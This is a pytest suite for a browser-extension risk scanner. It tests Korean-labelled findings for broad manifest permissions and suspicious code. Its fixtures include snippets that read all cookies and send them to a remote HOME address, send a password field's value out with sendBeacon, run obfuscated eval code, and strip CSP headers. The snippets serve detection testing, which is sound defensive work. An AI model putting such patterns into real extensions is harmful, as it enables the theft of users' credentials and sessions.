import io
import json
import time
import zipfile

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab.any_tool import tool_for_file, tool_for_text
from lab.extension_tool import KNOWN, SAMPLES, STRONG, look_file, look_text


def look(code="", **parts):
    return look_text(json.dumps({"manifest_version": 3, "name": "시험", "version": "1", **parts}, indent=1) + "\n" + code)


def titles(code="", **parts):
    return {i.title: i for i in look(code, **parts).issues}


@pytest.mark.parametrize("parts, severity, title", [
    ({"permissions": ["cookies"], "host_permissions": ["<all_urls>"]}, "높음", "모든 사이트의 로그인 쿠키를 읽을 수 있음"),
    ({"manifest_version": 2, "permissions": ["cookies", "*://*/*"]}, "높음", "모든 사이트의 로그인 쿠키를 읽을 수 있음"),
    ({"permissions": ["webRequest"], "host_permissions": ["https://*/*"]}, "중간", "모든 사이트로 오가는 요청을 볼 수 있음"),
    ({"content_scripts": [{"matches": ["<all_urls>"], "js": ["a.js"]}]}, "중간", "모든 사이트의 화면을 읽고 바꿀 수 있음"),
    ({"permissions": ["debugger"]}, "높음", "개발자 도구처럼 탭에 붙을 수 있음"),
    ({"permissions": ["tabCapture"]}, "중간", "화면을 찍을 수 있음"),
    ({"update_url": "https://update.example/x.xml"}, "높음", "스토어가 아닌 곳에서 새 판을 받음"),
    ({"content_security_policy": "script-src 'self' 'unsafe-eval'"}, "높음", "확장 화면에서 바깥 코드나 글을 실행할 수 있게 함"),
    ({"content_security_policy": {"extension_pages": "script-src 'self' https://cdn.example"}}, "중간", "확장 화면에서 바깥 코드나 글을 실행할 수 있게 함"),
    ({"externally_connectable": {"matches": ["http://shop.example/*"]}}, "중간", "아무나 확장 프로그램에 말을 걸 수 있음"),
    ({"web_accessible_resources": ["icon.png"]}, "낮음", "어느 사이트든 설치했는지 알아낼 수 있음"),
    ({"web_accessible_resources": [{"resources": ["popup.html"], "matches": ["<all_urls>"]}]}, "중간", "어느 사이트든 확장 프로그램의 화면을 끼워 넣을 수 있음"),
    ({"chrome_settings_overrides": {"homepage": "https://a.example"}}, "중간", "검색 엔진이나 첫 화면을 바꿈"),
])
def test_manifest(parts, severity, title):
    assert titles(**parts)[title].severity == severity


@pytest.mark.parametrize("parts", [
    {"permissions": ["activeTab", "scripting", "storage"]}, {"permissions": ["cookies"], "host_permissions": ["https://shop.example/*"]},
    {"update_url": "https://clients2.google.com/service/update2/crx"}, {"content_security_policy": {"extension_pages": "script-src 'self' 'wasm-unsafe-eval'; object-src 'self'"}},
    {"externally_connectable": {"matches": ["https://shop.example/*", "http://localhost/*"]}}, {"web_accessible_resources": [{"resources": ["a.png"], "matches": ["https://shop.example/*"]}]},
    {"optional_host_permissions": ["<all_urls>"]},
])
def test_narrow_manifests_are_quiet(parts):
    assert titles(**parts) == {}


@pytest.mark.parametrize("code, title", [
    ("const a = await chrome.cookies.getAll({});\nfetch(HOME, {body: a});", "쿠키를 읽고 바깥과 통신함"),
    ("document.querySelector('input[type=\"password\"]').value;\nnavigator.sendBeacon(HOME, v);", "비밀번호 칸을 찾고 바깥과 통신함"),
    ("s.src = 'https://cdn.example/a.js';", "바깥의 코드를 불러와 실행함"),
    ("eval(atob('YQ=='));", "알아보기 어렵게 꾸민 코드"),
    ("new Function(text)();", "글을 코드로 바꿔 실행함"),
    ("rules = [{ header: 'content-security-policy', operation: 'remove' }];", "사이트의 보안 헤더를 지우는 모양"),
    ("chrome.runtime.onMessageExternal.addListener((m, s, reply) => {\n  run(m);\n});", "누가 보낸 말인지 확인하지 않음"),
    ("window.addEventListener('message', (e) => {\n  chrome.runtime.sendMessage(e.data);\n});", "사이트가 보낸 말을 확장 프로그램에 그대로 넘김"),
])
def test_code(code, title):
    assert title in titles(code)


@pytest.mark.parametrize("code", [
    "const a = await chrome.cookies.getAll({});\nshow(a.length);", "const csp = 'content-security-policy';" + "\n" * 30 + "list.filter(x => x);",
    "chrome.runtime.onMessageExternal.addListener((m, sender) => {\n  if (sender.id !== OTHER) return;\n});",
    "window.addEventListener('message', (e) => {\n  if (e.source !== window) return;\n  chrome.runtime.sendMessage(e.data);\n});",
    "img.src = 'https://a.example/a.png';", "retrieval(x); evaluate(x);",
])
def test_ordinary_code_is_quiet(code):
    assert titles(code) == {}


def test_line_numbers_and_comments():
    looked = look_text('{\n  // 설명\n  "manifest_version": 3,\n  "homepage_url": "https://a.example" // 주소\n}\n// 코드\n\neval(x);\n')
    assert [i.source for i in looked.issues] == ["붙여 넣은 코드 3행: eval(x);"]


def box(files, head=b""):
    data = io.BytesIO()
    with zipfile.ZipFile(data, "w") as z:
        for name, text in files.items():
            z.writestr(name, text)
    return head + data.getvalue()


def test_files(client):  # noqa: F811
    manifest = json.dumps({"manifest_version": 3, "name": "상자", "version": "1"})
    raw = box({"상자-main/manifest.json": manifest, "상자-main/js/a.js": "eval(x)", "상자-main/_locales/ko/messages.json": "{}", "other.js": "eval(y)"}, b"Cr24" + b"\0" * 12)
    looked = look_file(raw)
    assert [i.source for i in looked.issues] == ["js/a.js 1행: eval(x)"] and looked.files == 1
    assert tool_for_file("a.crx", raw) == tool_for_file("a.zip", raw[16:]) == tool_for_file("manifest.json", manifest.encode()) == "extension_tool"
    assert tool_for_file("package.json", b'{"dependencies": {}}') != "extension_tool"
    page = send(client, "/tools/extension", file=(io.BytesIO(raw), "a.crx")).text
    assert "상자 1" in page and "js/a.js 1행" in page
    for bad in (b"PK\x03\x04" + b"x" * 50, raw[:-30], box({"a.js": ""}), box({"manifest.json": "[1]"}), b""):
        assert look_file(bad) is None


def test_odd_shapes():
    for value in (None, 1, "x", [1, None, {"matches": 3}], {"matches": {"a": 1}}, [[[]]]):
        for key in ("permissions", "host_permissions", "content_scripts", "web_accessible_resources", "externally_connectable", "content_security_policy", "chrome_settings_overrides", "update_url", "name", "manifest_version"):
            assert look(**{key: value})
    assert look_text("[" * 100_000) is None and look_text('{"a":' * 100_000) is None


def test_screen(client):  # noqa: F811
    page = send(client, "/tools/extension", sample="coupon").text
    assert "쿠키를 읽고 바깥과 통신함" in page and "아무것도 알리지 않음" in page and "api.coupon-helper.example" in page
    assert "찾지 못했습니다" in send(client, "/tools/extension", sample="dark").text
    assert "읽지 못했습니다" in send(client, "/tools/extension", text="x").text
    assert all(tool_for_text(text) == "extension_tool" for _n, text in SAMPLES.values()) and set(STRONG) <= set(KNOWN)


def test_large_input_is_fast():
    began = time.perf_counter()
    for piece in ("_0xabcd ", "eval ", "https://a.", 'token="', "content-security-policy ", "addEventListener('message'\n", "//"):
        look(piece * (200_000 // len(piece)))
        look_text('{"manifest_version": 3' + piece * (200_000 // len(piece)))
    assert time.perf_counter() - began < 8
